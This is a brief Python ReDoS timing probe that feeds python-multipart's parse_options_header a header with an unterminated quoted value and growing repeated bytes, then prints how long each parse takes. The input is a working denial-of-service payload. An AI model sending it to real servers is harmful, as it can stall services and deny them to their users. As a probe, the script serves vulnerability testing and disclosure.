#!/usr/bin/env python3
"""ReDoS timing probe for python-multipart parse_options_header.
Usage: redos_probe.py <repo_root> <n>...  (repo_root = dir containing multipart/)"""
import sys
import time
from pathlib import Path

root = Path(sys.argv[1])
sys.path.insert(0, str(root))
from multipart.multipart import parse_options_header  # noqa: E402

for n in [int(x) for x in sys.argv[2:]]:
    poc = b'text/plain; aaa="' + b"b" * n   # unterminated quoted value
    t0 = time.monotonic()
    parse_options_header(poc)
    print(f"n={n}: {time.monotonic() - t0:.3f}s")
